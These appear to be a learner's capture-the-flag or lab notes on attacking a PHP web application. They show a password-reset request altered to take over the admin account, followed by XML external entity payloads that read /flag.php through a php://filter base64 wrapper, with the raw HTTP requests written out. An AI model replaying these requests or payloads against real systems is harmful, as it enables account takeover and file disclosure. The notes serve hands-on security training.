/profile.php
/index.php
/settings.php

```
{
  "uid": "52",
  "username": "a.corrales",
  "full_name": "Amor Corrales",
  "company": "Administrator"
}
```

I will try to change her credentials so that I have admin access.

```
{"token":"e51a85fa-17ac-11ec-8e51-e78234eb7b0c"}
```

```
e51a85fa-17ac-11ec-8e51-e78234eb7b0c
```

Nothing was working so I did from this 
```
POST /reset.php HTTP/1.1
Host: 154.57.164.83:43817
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: http://154.57.164.83:43817/settings.php
Content-Type: application/x-www-form-urlencoded
Content-Length: 66
Origin: http://154.57.164.83:43817
DNT: 1
Connection: keep-alive
Cookie: PHPSESSID=1469l1lk7uopadk793ss3cd142; uid=74
Priority: u=4

uid=74&token=e51a8a14-17ac-11ec-8e67-a3c050fe0c26&password=test123
```

To this and I was able to change password of admin successfully.
```
GET /reset.php?uid=52&token=e51a85fa-17ac-11ec-8e51-e78234eb7b0c&password=test123 HTTP/1.1
Host: 154.57.164.83:43817
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: http://154.57.164.83:43817/settings.php
Origin: http://154.57.164.83:43817
DNT: 1
Connection: keep-alive
Cookie: PHPSESSID=1469l1lk7uopadk793ss3cd142; uid=52
Priority: u=4
```


Then in the admin panel I went thru alot of stuff and there was Add Event button. Upon clicking I filled some fields and I also found out two important things.
1)XML is being used.
2)name field is showing the content that we are providing.

So that gives us a clue that we can perform XXE here.

```
<!DOCTYPE email [ <!ENTITY company "Inlane Freight"> ]>
            <root>
            <name>&company;</name>
            <details>testevent1</details>
            <date>2323-02-07</date>
            </root>
```

![[Pasted image 20261215053505.png]]

```
<!DOCTYPE email [
  <!ENTITY company SYSTEM "php://filter/convert.base64-encode/resource=/flag.php">
]>
            <root>
            <name>&company;</name>
            <details>testevent1</details>
            <date>2323-02-07</date>
            </root>
            
```

![[Pasted image 20261215053753.png]]
i
